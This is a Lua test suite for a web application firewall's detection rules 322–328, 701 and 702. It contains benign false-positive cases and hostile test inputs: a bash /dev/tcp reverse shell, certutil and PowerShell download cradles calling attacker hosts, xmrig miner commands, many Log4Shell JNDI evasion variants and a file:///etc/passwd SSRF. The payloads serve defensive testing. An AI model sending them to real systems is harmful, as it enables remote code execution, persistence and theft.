-- What cfm_waf_severity_test.lua held of 322 to 328, 701 and 702 before their Lua went: which
-- of them hits what, at which tier.
_G.ngx = {
  now            = function() return 1000 end,
  decode_base64  = function(_) return nil end,
  log            = function(_, _) end,
  ERR            = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local function disable_all_rules()
  local snap = waf.get_config()
  for k, _ in pairs(snap) do
    if k:sub(1, 5) == "rule_" then
      waf.set_rule(k, "disabled")
    end
  end
end

local function fresh_ctx(overrides)
  local ctx = {
    uri     = "/",
    args    = "",
    method  = "GET",
    ip      = "1.2.3.4",
    headers = {},
    body    = "",
  }
  for k, v in pairs(overrides or {}) do ctx[k] = v end
  return ctx
end

-- ── Test 22: R1 reverse_shell — bash /dev/tcp in args (rule 322) ─────────────
do
  disable_all_rules()
  waf.set_rule("rule_reverse_shell", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    uri  = "/cgi-bin/exploit.cgi",
    args = "cmd=bash%20-i%20%3E%26%20/dev/tcp/1.2.3.4/4444",
  }))
  check(hit == true,                                "22: reverse_shell — hit")
  check(reason and reason:find("WAF_RCE:REVERSE_SHELL:BASH_TCP", 1, true),
                                                    "22: reverse_shell — reason")
  check(action == "logonly",                        "22: reverse_shell — logonly")
  check(rule_id == 322,                             "22: reverse_shell — rule id 322")
end

-- ── Test 23: R1 reverse_shell — python -c socket in POST body ────────────────
do
  disable_all_rules()
  waf.set_rule("rule_reverse_shell", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    method = "POST",
    body   = "code=python -c 'import socket;s=socket.socket()'",
  }))
  check(hit == true,                                                "23: reverse_shell — body hit")
  check(reason and reason:find("REVERSE_SHELL:PY_SOCKET", 1, true), "23: reverse_shell — PY_SOCKET tag")
end

-- ── Test 24: R1 reverse_shell — benign string doesn't fire ───────────────────
do
  disable_all_rules()
  waf.set_rule("rule_reverse_shell", "logonly")

  -- "import socket" alone (without "python -c") must not match.
  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = "Hello, this article explains how to import socket in python.",
  }))
  check(hit == false, "24: reverse_shell — bare 'import socket' prose, no hit")
end

-- ── Test 28: R2 persistence — crontab append in args (rule 323) ──────────────
do
  disable_all_rules()
  waf.set_rule("rule_persistence", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    args = "cmd=(crontab%20-l;%20echo%20miner)",
  }))
  check(hit == true,                                            "28: persistence — hit")
  check(reason and reason:find("PERSISTENCE:CRONTAB_APPEND", 1, true),
                                                                "28: persistence — tag")
  check(action == "logonly",                                    "28: persistence — logonly")
  check(rule_id == 323,                                         "28: persistence — rule id 323")
end

-- ── Test 29: R2 persistence — bare crontab mention doesn't fire ──────────────
do
  disable_all_rules()
  waf.set_rule("rule_persistence", "logonly")

  -- "crontab -l" alone is too benign to flag (admin tools list cron).
  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = "Run 'crontab -l' to list cron entries.",
  }))
  check(hit == false, "29: persistence — bare crontab -l prose, no hit")
end

-- ── Test 30: R3 rootkit_artifacts — LD_PRELOAD path in body (rule 324) ───────
do
  disable_all_rules()
  waf.set_rule("rule_rootkit_artifacts", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "evil=LD_PRELOAD=/tmp/x.so /usr/bin/id",
  }))
  check(hit == true,                                          "30: rootkit — hit")
  check(reason and reason:find("ROOTKIT:LD_PRELOAD_PATH", 1, true),
                                                              "30: rootkit — tag")
  check(action == "logonly",                                  "30: rootkit — logonly")
  check(rule_id == 324,                                       "30: rootkit — rule id 324")
end

-- ── Test 31: R3 rootkit_artifacts — bare LD_PRELOAD mention doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_rootkit_artifacts", "logonly")

  -- "LD_PRELOAD" without the =/ assignment shape is benign prose.
  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = "The LD_PRELOAD environment variable lets you preload a shared library.",
  }))
  check(hit == false, "31: rootkit — bare LD_PRELOAD prose, no hit")
end

-- ── Test 32: R4 lolbin — certutil downloader (rule 325) ──────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_lolbin", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "cmd=certutil -urlcache -split -f http://attacker/x.exe",
  }))
  check(hit == true,                                          "32: lolbin — hit")
  check(reason and reason:find("LOLBIN:CERTUTIL_URLCACHE", 1, true),
                                                              "32: lolbin — tag")
  check(action == "logonly",                                  "32: lolbin — logonly")
  check(rule_id == 325,                                       "32: lolbin — rule id 325")
end

-- ── Test 33: R4 lolbin — IEX-WebClient is R1's territory, not R4's ───────────
do
  disable_all_rules()
  waf.set_rule("rule_lolbin",        "logonly")
  waf.set_rule("rule_reverse_shell", "logonly")

  -- Pattern that's intentionally only in R1's table (not R4's). Asserts R4
  -- doesn't double-count it; the hit should come from rule 322, not 325.
  local hit, _reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "cmd=iex(new-object net.webclient).downloadstring('http://x')",
  }))
  check(hit == true,    "33: lolbin/r1 — IEX-WebClient hit")
  check(rule_id == 322, "33: lolbin/r1 — credited to R1 (322), not R4 (325)")
end

-- ── Test 34: C2 java_deserialize — base64 prefix in body (rule 326) ──────────
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "payload=rO0ABXNyABxqYXZhLnV0aWwuQXJyYXlMaXN0",
  }))
  check(hit == true,                                                "34: java_deserialize — hit")
  check(reason == "WAF_RCE:JAVA_DESERIALIZE:B64_PREFIX",            "34: java_deserialize — reason")
  check(action == "logonly",                                        "34: java_deserialize — logonly")
  check(rule_id == 326,                                             "34: java_deserialize — rule id 326")
end

-- ── Test 34b: java_deserialize — fbclid mid-token "rO0AB" must NOT fire ─────
-- The base64 magic "rO0AB" (base64 of AC ED 00 05) is only meaningful at a
-- value boundary. A Facebook click id is a long base64url token that can
-- carry the five chars in its middle by chance, e.g.
--   fbclid=...VrO0ABr5eDDx...   (captured 2026-05-31, a real
-- shopper arriving from m.facebook.com). It was challenged before the
-- boundary+case-sensitive fix. It must NOT match now.
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "challenge")

  local hit, reason = waf.check(fresh_ctx({
    args = "attribute_pa_size=9-12m&utm_source=fb&fbclid=IwZXh0bgNhZW0BMABhZGlkAasx5Aqevu5zcnRjVrO0ABr5eDDx-RiNJOZm96EjXRsCv8205Etw&koino=new_aud",
  }))
  check(hit == false, "34b: java_deserialize — fbclid mid-token rO0AB must NOT fire (got " .. tostring(reason) .. ")")
end

-- ── Test 34c: java_deserialize — lowercased "ro0ab" must NOT fire ──────────
-- Real Java base64 is always exactly "rO0AB"; a lowercased form never
-- decodes to the stream magic, so case-insensitive matching only added FP
-- surface. Verify the case-sensitive guard.
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "challenge")

  local hit = waf.check(fresh_ctx({ args = "token=xyzro0abxnyab" }))
  check(hit == false, "34c: java_deserialize — lowercased ro0ab must NOT fire")
end

-- ── Test 35: C2 java_deserialize — raw magic bytes in body ──────────────────
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")

  -- Construct a body with the raw 4-byte STREAM_MAGIC + STREAM_VERSION.
  local body = "garbagepre\xac\xed\x00\x05garbagepost"
  local hit, reason = waf.check(fresh_ctx({
    method = "POST",
    body   = body,
  }))
  check(hit == true,                                       "35: java_deserialize — raw magic hit")
  check(reason == "WAF_RCE:JAVA_DESERIALIZE:RAW_MAGIC",    "35: java_deserialize — RAW_MAGIC tag")
end

-- ── Test 36: C2 java_deserialize — hex form in args ──────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    args = "blob=aced00057372001c6a6176",
  }))
  check(hit == true,                                       "36: java_deserialize — hex hit")
  check(reason == "WAF_RCE:JAVA_DESERIALIZE:HEX_PREFIX",   "36: java_deserialize — HEX_PREFIX tag")
end

-- ── Test 37: C2 java_deserialize — Cookie header carries the gadget ──────────
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")

  local hit, reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    headers = { ["Cookie"] = "JSESSIONID=rO0ABXNyABF" },
  }))
  check(hit == true,                                               "37: java_deserialize — cookie hit")
  check(reason == "WAF_RCE:JAVA_DESERIALIZE:B64_PREFIX",           "37: java_deserialize — cookie reason")
  check(rule_id == 326,                                            "37: java_deserialize — cookie rule id")
end

-- ── Test 38: C2 java_deserialize — benign base64 doesn't fire ────────────────
do
  disable_all_rules()
  waf.set_rule("rule_java_deserialize", "logonly")

  -- "Hello world" base64 = "SGVsbG8gd29ybGQ=" — has no rO0AB prefix and
  -- no aced0005 substring. Verifies the detector doesn't fire on random b64.
  local hit = waf.check(fresh_ctx({
    args = "data=SGVsbG8gd29ybGQ=",
  }))
  check(hit == false, "38: java_deserialize — benign base64, no hit")
end

-- ── Test 46: X2-stratum ext — stratum+tcp:// fires rule 701 ─────────────────
do
  disable_all_rules()
  waf.set_rule("rule_ssrf", "logonly")

  local hit, reason, _ttl, _action, _hits, rule_id = waf.check(fresh_ctx({
    args = "url=stratum+tcp://pool.minexmr.com:4444",
  }))
  check(hit == true,                          "46: X2-stratum — hit")
  check(reason == "WAF_SSRF:SSRF_STRATUM",    "46: X2-stratum — reason")
  check(rule_id == 701,                       "46: X2-stratum — rule id 701 (folded, not new)")
end

-- ── Test 47: X1 c2_tunnel — pastebin raw URL in body (rule 702) ──────────────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "fetch=https://pastebin.com/raw/AbCdEf12",
  }))
  check(hit == true,                          "47: X1 c2_tunnel — hit")
  check(reason == "WAF_C2:TUNNEL:PASTEBIN_RAW", "47: X1 c2_tunnel — reason")
  check(action == "logonly",                  "47: X1 c2_tunnel — logonly")
  check(rule_id == 702,                       "47: X1 c2_tunnel — rule id 702")
end

-- ── Test 48: X1 c2_tunnel — Discord CDN attachment URL ──────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    args = "url=https://cdn.discordapp.com/attachments/123/456/payload.exe",
  }))
  check(hit == true,                                       "48: X1 c2_tunnel — discord hit")
  check(reason == "WAF_C2:TUNNEL:DISCORD_CDN",             "48: X1 c2_tunnel — discord tag")
end

-- ── Test 49: X1 c2_tunnel — bare pastebin.com without /raw/ doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  -- Pastebin homepage URLs don't have /raw/ — those are usually shared by
  -- humans, not used for C2.
  local hit = waf.check(fresh_ctx({
    args = "ref=https://pastebin.com/AbCdEf12",
  }))
  check(hit == false, "49: X1 c2_tunnel — bare pastebin.com without /raw/, no hit")
end

-- ── Test 50: X2 coinminer — xmrig invocation flag (rule 327) ────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "cmd=xmrig --url stratum+tcp://pool.example:4444 -u WALLET",
  }))
  check(hit == true,                                          "50: X2 coinminer — hit")
  check(reason and reason:find("COINMINER:XMRIG_URL", 1, true), "50: X2 coinminer — XMRIG_URL tag")
  check(action == "logonly",                                  "50: X2 coinminer — logonly")
  check(rule_id == 327,                                       "50: X2 coinminer — rule id 327")
end

-- ── Test 51: X2 coinminer — public pool hostname only ───────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    body = "config=pool.minexmr.com:5555",
  }))
  check(hit == true,                                                "51: X2 coinminer — pool hit")
  check(reason and reason:find("COINMINER:POOL_MINEXMR", 1, true),  "51: X2 coinminer — POOL_MINEXMR tag")
end

-- ── Test 72: rule_log4shell — evasion-variant body hit ──────────────────────
-- The bare "${jndi:" form is caught by rule_rce (320). rule_log4shell (328)
-- covers the lookup-syntax evasion that defeats substring matching on 320.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local body = [[{"x":"${${::-j}${::-n}${::-d}${::-i}:ldap://evil/a}"}]]
  local hit, reason, _ttl, action, _hits, waf_rule_id = waf.check(fresh_ctx({
    method  = "POST",
    body    = body,
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == true,                                          "72: log4shell — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "72: log4shell — reason prefix")
  check(action == "challenge",                                "72: log4shell — action=challenge")
  check(waf_rule_id == 328,                                   "72: log4shell — rule_id=328")
end

-- ── Test 73: rule_log4shell — header-borne ${lower:j} evasion ───────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({
    headers = { ["User-Agent"] = "${lower:jndi}:ldap://attacker/x" },
  }))
  check(hit == true,                                          "73: log4shell hdr — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "73: log4shell hdr — reason prefix")
  check(waf_rule_id == 328,                                   "73: log4shell hdr — rule_id=328")
end

-- ── Test 74: rule_log4shell — clean request must not fire ───────────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = [[{"price":"$10","template":"$user.name"}]],
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == false, "74: log4shell — clean POST does not fire")
end

-- ── Test 74a: rule_log4shell — every evasion tag fires ──────────────────────
-- One case per evasion family so a regression in any single branch is caught.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local cases = {
    { args = "x=${env:FOO}",                             expect = "ENV"         },
    { args = "x=${sys:user.home}",                       expect = "SYS"         },
    { args = "x=${main:0}",                              expect = "MAIN"        },
    { args = "x=${date:yyyy}",                           expect = "DATE"        },
    { args = "x=${base64:Zm9v}",                         expect = "BASE64"      },
    { args = "x=${upper:J}ndi:ldap://e/a",               expect = "UPPER"       },
    { args = "x=${::-j}ndi:ldap://e/a",                  expect = "DEFAULT_VAL" },
  }
  for _, c in ipairs(cases) do
    local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({ args = c.args }))
    check(hit == true,
          "74a/" .. c.expect .. ": hit=true (args=" .. c.args .. ")")
    check(reason and reason:find("WAF_CVE:LOG4SHELL:" .. c.expect, 1, true),
          "74a/" .. c.expect .. ": tag present (got " .. tostring(reason) .. ")")
    check(waf_rule_id == 328,
          "74a/" .. c.expect .. ": rule_id=328")
  end
end

-- ── Test 74b: rule_log4shell at challenge_v2 — only the Log4Shell tags bite ─
-- 2026-11-01: 328 ships at challenge_v2, but the template-shaped tags (NESTED,
-- ENV, SYS, MAIN, DATE, BASE64) stay logonly at any mode: WAF_CVE is high-risk
-- and armed, so a cleared customer's challenge-tier hit is a 403 and a ban.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge_v2")

  -- The fleet's real hits: JNDI in X-Api-Version / Referer from a scanner.
  local hit, reason, _ttl, action, _hits, rid = waf.check(fresh_ctx({
    headers = { ["x-api-version"] = "${jndi:ldap://1.2.3.4:1389/a}",
                ["user-agent"] = "Mozilla/5.0 (compatible; scanner/1.0)" },
  }))
  check(hit == true and rid == 328,                              "74b: JNDI header — hit 328")
  check(reason == "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version",    "74b: JNDI header — tag (got " .. tostring(reason) .. ")")
  check(action == "challenge_v2",                                "74b: JNDI header — challenge_v2 (got " .. tostring(action) .. ")")

  -- The classic nested default-value payload is DEFAULT_VAL, not NESTED, so
  -- it is enforced (in args/body and in a header).
  local _, r1, _, a1 = waf.check(fresh_ctx({ args = "x=${${::-j}${::-n}${::-d}${::-i}:ldap://e/a}" }))
  check(r1 == "WAF_CVE:LOG4SHELL:DEFAULT_VAL",                   "74b: ${${::-j} args — DEFAULT_VAL (got " .. tostring(r1) .. ")")
  check(a1 == "challenge_v2",                                    "74b: ${${::-j} args — challenge_v2 (got " .. tostring(a1) .. ")")
  local _, r2, _, a2 = waf.check(fresh_ctx({ headers = { ["user-agent"] = "${${lower:j}ndi:ldap://e/a}" } }))
  check(r2 == "WAF_CVE:LOG4SHELL:LOWER:HDR:user-agent",          "74b: ${${lower:j} header — LOWER (got " .. tostring(r2) .. ")")
  check(a2 == "challenge_v2",                                    "74b: ${${lower:j} header — challenge_v2 (got " .. tostring(a2) .. ")")
  local _, _, _, a3 = waf.check(fresh_ctx({ args = "x=${upper:J}ndi:ldap://e/a" }))
  check(a3 == "challenge_v2",                                    "74b: UPPER — challenge_v2 (got " .. tostring(a3) .. ")")

  -- Lookups that RESOLVE to a jndi lookup (defaults with any name length,
  -- quoted date literals, case conversions nested inside) are RESOLVED.
  local long = ("a"):rep(200)
  local resolved = {
    { args = "x=${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://e/a}", want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { headers = { ["user-agent"] = "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["user-agent"] = "${${env:" .. long .. ":-j}ndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["x-api-version"] = "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:x-api-version" },
    { args = "x=${${sys:x:-j}${sys:x:-n}di:ldap://e/a}",            want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { args = "x=${${env:a:-${env:b:-j}}ndi:ldap://e/a}",           want = "WAF_CVE:LOG4SHELL:RESOLVED" },
  }
  for i, c in ipairs(resolved) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/resolved " .. i .. ": " .. c.want .. " challenge_v2 (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- Template / shell defaults resolve to plain text: not enforced. A glued
  -- default with no outer ${ spells "jndi:" but no lookup: weak too.
  for _, v in ipairs({ "x=${env:HOME:-/root}", "x=echo ${1:-x} done", "x=${sys:p:-8080}",
                       "x=echo ${PREFIX:-/}usr/bin", "x=${env:FOO:-j}ndi:ldap://e/a",
                       "tpl=`${${item}.name}`" }) do
    local _, r, _, a = waf.check(fresh_ctx({ args = v }))
    check(a == nil or a == "logonly", "74b: " .. v .. " — not enforced (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- The unwrap is bounded (LOOKUP_PASSES = 8): a `j` 7 defaults deep still
  -- resolves (7 + the jndi pass); one 9 deep runs out of passes with lookups
  -- still nested, which is DEEP (enforced), not a pass.
  local function nest(depth)
    local inner = "j"
    for _ = 1, depth do inner = "${env:a:-" .. inner .. "}" end
    return "x=${" .. inner .. "ndi:ldap://e/a}"
  end
  local _, r7, _, a7 = waf.check(fresh_ctx({ args = nest(7) }))
  check(r7 == "WAF_CVE:LOG4SHELL:RESOLVED" and a7 == "challenge_v2", "74b: 7 deep resolves (got " .. tostring(r7) .. " " .. tostring(a7) .. ")")
  local _, r9, _, a9 = waf.check(fresh_ctx({ args = nest(9) }))
  check(r9 == "WAF_CVE:LOG4SHELL:DEEP" and a9 == "challenge_v2", "74b: 9 deep — DEEP challenge_v2 (got " .. tostring(r9) .. " " .. tostring(a9) .. ")")
  -- Many flat lookups (a long template) are not deep.
  local _, rf, _, af = waf.check(fresh_ctx({ args = "x=" .. ("${env:a} "):rep(50) }))
  check(rf == "WAF_CVE:LOG4SHELL:ENV" and af == "logonly", "74b: 50 flat lookups — ENV logonly (got " .. tostring(rf) .. " " .. tostring(af) .. ")")

  -- A weak tag elsewhere in the request must not mask a strong one.
  local mixed = {
    { args = "q=${date:yyyy}", headers = { ["x-api-version"] = "${jndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { headers = { ["referer"] = "${date:x}", ["x-api-version"] = "${jndi:ldap://e/a}",
                  ["x-b"] = "${env:A}", ["x-c"] = "${base64:Zm9v}" },
      want = "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version" },
    { args = "a=${${x}}&b=${upper:J}ndi:ldap://e/a", want = "WAF_CVE:LOG4SHELL:UPPER" },
  }
  for i, c in ipairs(mixed) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/mixed " .. i .. ": " .. c.want .. " (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end

  -- Template-shaped tags: recorded, never enforced.
  local held = {
    { args = "tpl=`${${item}.name}`",   tag = "NESTED" },
    { args = "x=${env:HOME}",           tag = "ENV"    },
    { args = "x=${sys:user.home}",      tag = "SYS"    },
    { args = "x=${main:0}",             tag = "MAIN"   },
    { args = "x=${date:yyyy-MM-dd}",    tag = "DATE"   },
    { args = "x=${base64:Zm9v}",        tag = "BASE64" },
  }
  for _, c in ipairs(held) do
    local h, r, _, a, _, id = waf.check(fresh_ctx({ args = c.args }))
    check(h == true and id == 328,                               "74b/" .. c.tag .. ": still recorded")
    check(r == "WAF_CVE:LOG4SHELL:" .. c.tag,                    "74b/" .. c.tag .. ": tag (got " .. tostring(r) .. ")")
    check(a == "logonly",                                        "74b/" .. c.tag .. ": logonly at challenge_v2 (got " .. tostring(a) .. ")")
  end
  local _, rh, _, ah = waf.check(fresh_ctx({ headers = { ["x-a"] = "${date:}" } }))
  check(rh == "WAF_CVE:LOG4SHELL:DATE:HDR:x-a" and ah == "logonly", "74b: DATE header — logonly (got " .. tostring(rh) .. " " .. tostring(ah) .. ")")
end

-- ── Test 77d: rule_ssrf — SSRF_FTP suppressed on /wp-admin/ ---------------
-- Real Greek admins using WP All Import (pmxi-*) plugins were challenged
-- because the plugin stores ftp:// URLs in its options table. The carve
-- suppresses only the SSRF_FTP tag on /wp-admin/* paths; other SSRF tags
-- (FILE, GOPHER, DICT, LDAP, etc.) still fire because no benign WP plugin
-- stores those schemes as plugin state.
do
  disable_all_rules()
  waf.set_rule("rule_ssrf", "logonly")

  -- SSRF_FTP on /wp-admin/ — must NOT fire.
  local hit = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=pmxi-admin-manage&id=11&action=options&import_from=ftp://example.com/data.csv",
  }))
  check(hit == false, "77d: ssrf — SSRF_FTP on /wp-admin/ must NOT fire")

  -- SSRF_FTP on a public path — must still fire.
  local hit2, reason2 = waf.check(fresh_ctx({
    uri  = "/page",
    args = "url=ftp://attacker.com/x",
  }))
  check(hit2 == true,                            "77d: ssrf — SSRF_FTP on public path must still fire")
  check(reason2 == "WAF_SSRF:SSRF_FTP",          "77d: ssrf — exact tag SSRF_FTP (got " .. tostring(reason2) .. ")")

  -- SSRF_FILE on /wp-admin/ — must still fire (only SSRF_FTP is carved out).
  local hit3, reason3 = waf.check(fresh_ctx({
    uri  = "/wp-admin/admin.php",
    args = "page=foo&path=file:///etc/passwd",
  }))
  check(hit3 == true,                            "77d: ssrf — SSRF_FILE on /wp-admin/ must still fire")
  check(reason3 == "WAF_SSRF:SSRF_FILE",         "77d: ssrf — exact tag SSRF_FILE (got " .. tostring(reason3) .. ")")
end

if fails > 0 then
  io.stderr:write(string.format("cfm_waf severity tests (322 to 328, 701, 702): %d FAILED\n", fails))
  os.exit(1)
end
print("ok: cfm_waf severity (322 to 328, 701, 702)")
